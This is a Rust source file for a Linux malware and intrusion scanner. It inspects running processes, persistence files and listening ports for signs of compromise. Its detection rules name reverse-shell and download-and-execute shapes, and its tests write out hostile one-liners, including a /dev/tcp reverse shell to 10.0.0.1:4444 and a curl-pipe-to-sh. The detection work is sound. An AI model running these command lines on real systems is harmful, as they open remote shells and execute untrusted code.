//! Tier 2 (Full): /proc snapshot, persistence audit, network snapshot,
//! external data-only rules, parallel directory scan. Hand-read /proc, std only.
//!
//! Every entry point returns the shared `Verdict` type from the crate root,
//! so the CLI (`virust procs`, `virust audit`, `virust scan --jobs`) renders
//! Full findings through the same text/JSON path as Mini file scans.

use crate::{Category, ExtRule, Finding, Verdict};
use std::path::{Path, PathBuf};

/// Parse external rules: simple TOML-like subset we own.
/// [[rule]]\n id="x"\n points=10\n pattern="..."
pub fn parse_rules(text: &str) -> Result<Vec<ExtRule>, String> {
    let mut rules = Vec::new();
    let (mut id, mut points, mut pattern) = (None::<String>, 10u32, None::<String>);
    let flush = |id: &mut Option<String>,
                 points: &mut u32,
                 pattern: &mut Option<String>,
                 rules: &mut Vec<ExtRule>|
     -> Result<(), String> {
        if let (Some(i), Some(p)) = (id.take(), pattern.take()) {
            rules.push(ExtRule {
                id: i,
                points: *points,
                pattern: p,
            });
        } else if id.is_some() || pattern.is_some() {
            return Err("rule missing id or pattern".into());
        }
        *points = 10;
        Ok(())
    };
    for (ln, raw) in text.lines().enumerate() {
        let line = raw.trim();
        if line.is_empty() || line.starts_with('#') {
            continue;
        }
        if line == "[[rule]]" {
            flush(&mut id, &mut points, &mut pattern, &mut rules)?;
            continue;
        }
        let (k, val) = line
            .split_once('=')
            .ok_or(format!("line {}: expected key=value", ln + 1))?;
        let val = val.trim().trim_matches('"');
        match k.trim() {
            "id" => id = Some(val.to_string()),
            "pattern" => pattern = Some(val.to_string()),
            "points" => {
                points = val
                    .parse()
                    .map_err(|_| format!("line {}: bad points", ln + 1))?
            }
            other => return Err(format!("line {}: unknown key {}", ln + 1, other)),
        }
    }
    flush(&mut id, &mut points, &mut pattern, &mut rules)?;
    Ok(rules)
}

#[derive(Clone, Debug, Default)]
pub struct ProcInfo {
    pub pid: u32,
    pub ppid: u32,
    pub comm: String,
    pub exe: String,
    pub cmdline: String,
}

/// Snapshot running processes from local /proc (pid, exe, cmdline,
/// parentage); local read only, nothing is uploaded.
pub fn read_procs() -> Vec<ProcInfo> {
    let mut out = Vec::new();
    let Ok(rd) = std::fs::read_dir("/proc") else {
        return out;
    };
    for e in rd.flatten() {
        let name = e.file_name().to_string_lossy().into_owned();
        let Ok(pid) = name.parse::<u32>() else {
            continue;
        };
        let base = format!("/proc/{}", pid);
        let comm = std::fs::read_to_string(format!("{}/comm", base))
            .map(|s| s.trim().to_string())
            .unwrap_or_default();
        let exe = std::fs::read_link(format!("{}/exe", base))
            .map(|p| p.to_string_lossy().into_owned())
            .unwrap_or_default();
        let cmdline = std::fs::read(format!("{}/cmdline", base))
            .map(|b| {
                b.split(|&c| c == 0)
                    .filter(|s| !s.is_empty())
                    .map(|s| String::from_utf8_lossy(s).into_owned())
                    .collect::<Vec<_>>()
                    .join(" ")
            })
            .unwrap_or_default();
        let ppid = std::fs::read_to_string(format!("{}/stat", base))
            .ok()
            .and_then(|s| {
                // comm in parens may contain spaces; fields after last ')'
                let after = s.rsplit(')').next()?;
                after.split_whitespace().nth(1)?.parse().ok()
            })
            .unwrap_or(0);
        out.push(ProcInfo {
            pid,
            ppid,
            comm,
            exe,
            cmdline,
        });
    }
    out
}

/// Telemetry sequence heuristics: judge process *behavior*
/// from cmdline + ancestry, not just file bytes. Privacy: everything is
/// read from local /proc, scored locally, printed locally. No telemetry
/// leaves the box, nothing is uploaded, no history is stored.
pub fn lolbin_findings(cmdline: &str) -> Vec<Finding> {
    let c = cmdline.to_lowercase();
    let mut out = Vec::new();
    let download = c.contains("curl ")
        || c.contains("wget ")
        || c.contains("certutil")
        || c.contains("bitsadmin")
        || c.contains("aria2c")
        || c.contains("python") && c.contains("urllib")
        || c.contains("perl -e") && c.contains("lwp");
    let pipe_shell =
        c.contains("| sh") || c.contains("|sh") || c.contains("| bash") || c.contains("|bash");
    if download && pipe_shell {
        out.push(Finding::new(
            "behavior.download-pipe-shell",
            Category::Behavior,
            25,
            format!("download piped into shell: {}", cmdline),
        ));
    }
    if (c.contains("base64 -d")
        || c.contains("base64 --decode")
        || c.contains("openssl enc -d")
        || c.contains("xxd -r"))
        && (pipe_shell || c.contains("eval") || c.contains("chmod +x"))
    {
        out.push(Finding::new(
            "behavior.decode-exec",
            Category::Behavior,
            25,
            format!("decode feeding exec: {}", cmdline),
        ));
    }
    if c.contains("/dev/tcp/") {
        out.push(Finding::new(
            "behavior.dev-tcp-shell",
            Category::Behavior,
            25,
            format!("/dev/tcp shell shape: {}", cmdline),
        ));
    }
    if c.contains("nc -e") || c.contains("ncat -e") || c.contains("socat exec") {
        out.push(Finding::new(
            "behavior.netcat-exec",
            Category::Behavior,
            25,
            format!("netcat/socat exec shell: {}", cmdline),
        ));
    }
    if (c.contains("chmod +x") || c.contains("chmod 777"))
        && (c.contains("/tmp/") || c.contains("/dev/shm/"))
    {
        out.push(Finding::new(
            "behavior.chmod-writable-exec",
            Category::Behavior,
            15,
            format!("chmod +x on writable-dir file: {}", cmdline),
        ));
    }
    if c.contains("history -c")
        || c.contains("unset histfile")
        || c.contains("rm -rf /var/log")
        || c.contains("shred /var/log")
    {
        out.push(Finding::new(
            "behavior.anti-forensics",
            Category::Behavior,
            15,
            format!("history/log destruction shape: {}", cmdline),
        ));
    }
    out
}

/// Ancestry sequence: browser/office -> shell -> download tool is the
/// classic drive-by chain; each hop alone is weak, the sequence is not.
pub fn sequence_findings(
    p: &ProcInfo,
    by_pid: &std::collections::HashMap<u32, &ProcInfo>,
) -> Vec<Finding> {
    let mut out = Vec::new();
    let is_shell = |n: &str| ["sh", "bash", "dash", "zsh", "fish"].contains(&n);
    let is_spawner = |n: &str| {
        [
            "firefox",
            "chrome",
            "chromium",
            "soffice",
            "libreoffice",
            "nginx",
            "apache2",
            "httpd",
            "thunderbird",
        ]
        .iter()
        .any(|s| n.contains(s))
    };
    let is_download = |p: &ProcInfo| {
        ["curl", "wget", "aria2c", "certutil", "bitsadmin"].contains(&p.comm.as_str())
    };
    if let Some(parent) = by_pid.get(&p.ppid) {
        if is_download(p) && is_shell(&parent.comm) {
            if let Some(grand) = by_pid.get(&parent.ppid) {
                if is_spawner(&grand.comm) {
                    out.push(Finding::new(
                        "behavior.browser-shell-download",
                        Category::Behavior,
                        30,
                        format!(
                            "{} -> {} -> {} download chain (drive-by shape)",
                            grand.comm, parent.comm, p.comm
                        ),
                    ));
                }
            }
        }
        if is_shell(&p.comm) && is_spawner(&parent.comm) && !lolbin_findings(&p.cmdline).is_empty()
        {
            out.push(Finding::new(
                "behavior.spawner-shell-lolbin",
                Category::Behavior,
                20,
                format!("shell from {} running LOLBin cmdline", parent.comm),
            ));
        }
    }
    out
}

/// Score the /proc snapshot for deleted/memfd executables, RWX mappings,
/// masquerading, and odd parentage; backs `virust procs`.
pub fn scan_procs() -> Vec<Verdict> {
    let procs = read_procs();
    let by_pid: std::collections::HashMap<u32, &ProcInfo> =
        procs.iter().map(|p| (p.pid, p)).collect();
    let mut verdicts = Vec::new();
    for p in &procs {
        let mut v = Verdict {
            path: format!("pid:{} {}", p.pid, p.comm),
            format: "process".into(),
            ..Default::default()
        };
        if p.exe.contains("(deleted)") {
            if p.exe.contains("/memfd:") {
                v.findings.push(Finding::new(
                    "proc.memfd-exe",
                    Category::Process,
                    30,
                    format!("exe is memfd (fileless): {}", p.exe),
                ));
            } else {
                v.findings.push(Finding::new(
                    "proc.deleted-exe",
                    Category::Process,
                    20,
                    format!("exe deleted while running: {}", p.exe),
                ));
            }
        }
        for dir in ["/tmp/", "/dev/shm/", "/var/tmp/"] {
            if p.exe.starts_with(dir) {
                v.findings.push(Finding::new(
                    "proc.exe-writable-dir",
                    Category::Process,
                    15,
                    format!("exe in writable dir: {}", p.exe),
                ));
            }
        }
        // Masquerade: kernel-thread style name but userspace exe, or comm != exe base.
        if p.comm.starts_with('[') && !p.exe.is_empty() {
            v.findings.push(Finding::new(
                "proc.masquerade-kthread",
                Category::Process,
                25,
                format!(
                    "comm {:?} looks like kernel thread but exe {}",
                    p.comm, p.exe
                ),
            ));
        } else if !p.exe.is_empty() && !p.comm.is_empty() {
            let base = Path::new(p.exe.trim_end_matches(" (deleted)"))
                .file_name()
                .map(|s| s.to_string_lossy().into_owned())
                .unwrap_or_default();
            // comm truncated to 15 chars by kernel; compare prefix.
            if !base.starts_with(&p.comm) && !p.comm.starts_with(&base[..base.len().min(15)]) {
                v.findings.push(Finding::new(
                    "proc.comm-exe-mismatch",
                    Category::Process,
                    10,
                    format!("comm {:?} != exe basename {:?}", p.comm, base),
                ));
            }
        }
        // Odd parentage: browser/office/web-server spawning a shell.
        if let Some(parent) = by_pid.get(&p.ppid) {
            let shell = ["sh", "bash", "dash", "zsh", "fish"].contains(&p.comm.as_str());
            let spawner = [
                "firefox",
                "chrome",
                "chromium",
                "soffice.bin",
                "libreoffice",
                "nginx",
                "apache2",
                "httpd",
                "mysqld",
                "postgres",
            ]
            .iter()
            .any(|s| parent.comm.contains(s));
            if shell && spawner {
                v.findings.push(Finding::new(
                    "proc.odd-parentage",
                    Category::Process,
                    20,
                    format!(
                        "shell {} spawned by {} (pid {})",
                        p.comm, parent.comm, parent.pid
                    ),
                ));
            }
        }
        v.findings.extend(lolbin_findings(&p.cmdline));
        v.findings.extend(sequence_findings(p, &by_pid));
        // RWX / anonymous executable mappings.
        if let Ok(maps) = std::fs::read_to_string(format!("/proc/{}/maps", p.pid)) {
            let mut rwx = 0;
            let mut anon_x = 0;
            for line in maps.lines() {
                let mut it = line.split_whitespace();
                let _addr = it.next();
                let perms = it.next().unwrap_or("");
                let path = line.split_whitespace().nth(5).unwrap_or("");
                if perms.starts_with("rwx") {
                    rwx += 1;
                }
                if perms.len() >= 3
                    && perms.as_bytes()[2] == b'x'
                    && (path.is_empty() || path.starts_with('['))
                    && !path.contains("[vdso]")
                {
                    anon_x += 1;
                }
            }
            if rwx > 0 {
                v.findings.push(Finding::new(
                    "proc.rwx-mapping",
                    Category::Process,
                    15,
                    format!("{} RWX mapping(s) (JITs do this too; corroborate)", rwx),
                ));
            }
            if anon_x > 2 {
                v.findings.push(Finding::new(
                    "proc.anon-exec-mapping",
                    Category::Process,
                    10,
                    format!("{} anonymous executable mapping(s)", anon_x),
                ));
            }
        }
        if let Ok(env) = std::fs::read(format!("/proc/{}/environ", p.pid)) {
            if memchr::memmem::find(
                &env,
                &crate::xor_decode(b"\x16\x1e\x05\x0a\x08\x1f\x16\x15\x1b\x1e\x67"),
            )
            .is_some()
            {
                v.findings.push(Finding::new(
                    "proc.ld-preload",
                    Category::Process,
                    15,
                    "LD_PRELOAD set in process environment",
                ));
            }
        }
        if !v.findings.is_empty() {
            verdicts.push(v);
        }
    }
    verdicts
}

/// Persistence audit: cron, systemd units, authorized_keys, shell profiles,
/// ld.so.preload. Reuses file heuristics with path context.
pub fn audit_persistence() -> Vec<Verdict> {
    let mut targets: Vec<PathBuf> = Vec::new();
    for p in ["/etc/crontab", "/etc/ld.so.preload", "/etc/rc.local"] {
        targets.push(PathBuf::from(p));
    }
    for dir in [
        "/etc/cron.d",
        "/etc/cron.hourly",
        "/etc/cron.daily",
        "/etc/systemd/system",
        "/usr/lib/systemd/system",
    ] {
        collect_files(Path::new(dir), 1, &mut targets);
    }
    if let Ok(home) = std::env::var("HOME") {
        for rel in [
            ".ssh/authorized_keys",
            ".bashrc",
            ".profile",
            ".zshrc",
            ".config/systemd/user",
            ".config/cron",
        ] {
            targets.push(PathBuf::from(&home).join(rel));
        }
        collect_files(
            &PathBuf::from(&home).join(".config/systemd/user"),
            1,
            &mut targets,
        );
    }
    let mut out = Vec::new();
    for t in targets {
        let Ok(data) = std::fs::read(&t) else {
            continue;
        };
        if data.len() > 4 << 20 {
            continue;
        }
        let mut v = crate::scan_bytes(&t.to_string_lossy(), &data);
        v.format = "persistence".into();
        let text = String::from_utf8_lossy(&data);
        if t.to_string_lossy().ends_with("ld.so.preload") && !text.trim().is_empty() {
            v.findings.push(Finding::new(
                "persistence.ld-so-preload",
                Category::Persistence,
                25,
                format!("non-empty /etc/ld.so.preload: {}", text.trim()),
            ));
        }
        for (pat, id, pts, why) in [
            (
                b"\x39\x2f\x28\x36\x7a" as &[u8],
                "persistence.curl",
                10,
                "curl in persistence location",
            ),
            (
                b"\x26\x7a\x29\x32" as &[u8],
                "persistence.pipe-sh",
                15,
                "pipe-to-shell in persistence location",
            ),
            (
                b"\x75\x2e\x37\x2a\x75" as &[u8],
                "persistence.tmp-exec",
                12,
                "executes from /tmp",
            ),
            (
                b"\x75\x3e\x3f\x2c\x75\x29\x32\x37\x75" as &[u8],
                "persistence.shm-exec",
                12,
                "executes from /dev/shm",
            ),
            (
                b"\x38\x3b\x29\x3f\x6c\x6e\x7a\x77\x3e" as &[u8],
                "persistence.base64",
                12,
                "base64 decode in persistence location",
            ),
            (
                b"\x70\x7a\x70\x7a\x70\x7a\x70\x7a\x70" as &[u8],
                "persistence.every-minute",
                8,
                "every-minute cron job",
            ),
            (
                b"\x1f\x22\x3f\x39\x09\x2e\x3b\x28\x2e\x67\x75\x32\x35\x37\x3f" as &[u8],
                "persistence.execstart-home",
                8,
                "systemd ExecStart from home dir",
            ),
            (
                b"\x1f\x22\x3f\x39\x09\x2e\x3b\x28\x2e\x67\x75\x2e\x37\x2a" as &[u8],
                "persistence.execstart-tmp",
                15,
                "systemd ExecStart from /tmp",
            ),
        ] {
            if text.contains(&String::from_utf8_lossy(&crate::xor_decode(pat)).into_owned()) {
                v.findings
                    .push(Finding::new(id, Category::Persistence, pts, why));
            }
        }
        if !v.findings.is_empty() {
            out.push(v);
        }
    }
    out
}

/// Bounded recursive file collection for the persistence audit.
fn collect_files(dir: &Path, depth: usize, out: &mut Vec<PathBuf>) {
    if depth == 0 {
        return;
    }
    if let Ok(rd) = std::fs::read_dir(dir) {
        for e in rd.flatten() {
            let p = e.path();
            if p.is_dir() {
                collect_files(&p, depth - 1, out);
            } else {
                out.push(p);
            }
        }
    }
}

/// Network snapshot: listening sockets + established count from /proc/net.
pub fn net_snapshot() -> Verdict {
    let mut v = Verdict {
        path: "net-snapshot".into(),
        format: "network".into(),
        ..Default::default()
    };
    for f in ["/proc/net/tcp", "/proc/net/tcp6"] {
        let Ok(text) = std::fs::read_to_string(f) else {
            continue;
        };
        let mut listening = Vec::new();
        let mut established = 0;
        for line in text.lines().skip(1) {
            let cols: Vec<&str> = line.split_whitespace().collect();
            if cols.len() < 4 {
                continue;
            }
            let local = cols[1];
            let state = cols[3];
            if let Some((_, port_hex)) = local.rsplit_once(':') {
                if let Ok(port) = u16::from_str_radix(port_hex, 16) {
                    match state {
                        "0A" => listening.push(port), // LISTEN
                        "01" => established += 1,     // ESTABLISHED
                        _ => {}
                    }
                }
            }
        }
        listening.sort_unstable();
        listening.dedup();
        for port in &listening {
            if [4444, 5555, 6666, 1337, 31337, 12345].contains(port) {
                v.findings.push(Finding::new(
                    "net.suspicious-listen-port",
                    Category::Context,
                    10,
                    format!("listening on commonly-abused port {} ({})", port, f),
                ));
            }
        }
        v.errors.push(format!(
            "{}: {} listening ports {:?}, {} established",
            f,
            listening.len(),
            &listening[..listening.len().min(20)],
            established
        ));
    }
    v
}

/// Parallel directory scan with std scoped threads.
pub fn scan_paths_parallel(
    paths: &[PathBuf],
    jobs: usize,
    max_size: u64,
    rules: &[ExtRule],
) -> Vec<Verdict> {
    let mut files = Vec::new();
    for p in paths {
        collect_all(p, &mut files);
    }
    if jobs <= 1 || files.len() < 8 {
        return files
            .iter()
            .map(|f| crate::scan_file(f, max_size, rules))
            .collect();
    }
    let jobs = jobs.min(files.len());
    let chunk = files.len().div_ceil(jobs);
    std::thread::scope(|s| {
        let handles: Vec<_> = files
            .chunks(chunk)
            .map(|c| {
                s.spawn(move || {
                    c.iter()
                        .map(|f| crate::scan_file(f, max_size, rules))
                        .collect::<Vec<_>>()
                })
            })
            .collect();
        handles
            .into_iter()
            .flat_map(|h| h.join().unwrap_or_default())
            .collect()
    })
}

/// Recursively collect every file under a path for parallel scanning.
pub fn collect_all(p: &Path, out: &mut Vec<PathBuf>) {
    let Ok(md) = std::fs::symlink_metadata(p) else {
        return;
    };
    if md.is_dir() {
        if let Ok(rd) = std::fs::read_dir(p) {
            for e in rd.flatten() {
                collect_all(&e.path(), out);
            }
        }
    } else if md.is_file() {
        out.push(p.to_path_buf());
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn parse_rules_ok() {
        let r = parse_rules("[[rule]]\nid=\"x.y\"\npoints=12\npattern=\"evil\"\n").unwrap();
        assert_eq!(r.len(), 1);
        assert_eq!(r[0].points, 12);
    }
    #[test]
    fn parse_rules_bad() {
        assert!(parse_rules("nonsense").is_err());
    }
    #[test]
    fn procs_readable() {
        let p = read_procs();
        assert!(p.iter().any(|x| x.pid == std::process::id()));
    }
    #[test]
    fn net_snapshot_runs() {
        let _ = net_snapshot();
    }
    #[test]
    fn persistence_runs() {
        let _ = audit_persistence();
    }
    #[test]
    fn lolbin_cmdlines() {
        assert!(!lolbin_findings("sh -c curl -s http://x.invalid/a | sh").is_empty());
        assert!(!lolbin_findings("bash -c echo aGk= | base64 -d | bash").is_empty());
        assert!(!lolbin_findings("bash -i >& /dev/tcp/10.0.0.1/4444 0>&1").is_empty());
        assert!(lolbin_findings("curl -o file.tar.gz https://example.com/f").is_empty());
        assert!(lolbin_findings("ls -la /home").is_empty());
    }
    #[test]
    fn sequence_browser_shell_download() {
        let mk = |pid, ppid, comm: &str| ProcInfo {
            pid,
            ppid,
            comm: comm.into(),
            exe: format!("/usr/bin/{}", comm),
            cmdline: comm.into(),
        };
        let procs = [mk(1, 0, "firefox"), mk(2, 1, "bash"), mk(3, 2, "curl")];
        let by: std::collections::HashMap<u32, &ProcInfo> =
            procs.iter().map(|p| (p.pid, p)).collect();
        assert!(!sequence_findings(&procs[2], &by).is_empty());
        let benign = [mk(1, 0, "bash"), mk(2, 1, "curl")];
        let by2: std::collections::HashMap<u32, &ProcInfo> =
            benign.iter().map(|p| (p.pid, p)).collect();
        assert!(sequence_findings(&benign[1], &by2).is_empty());
    }
}
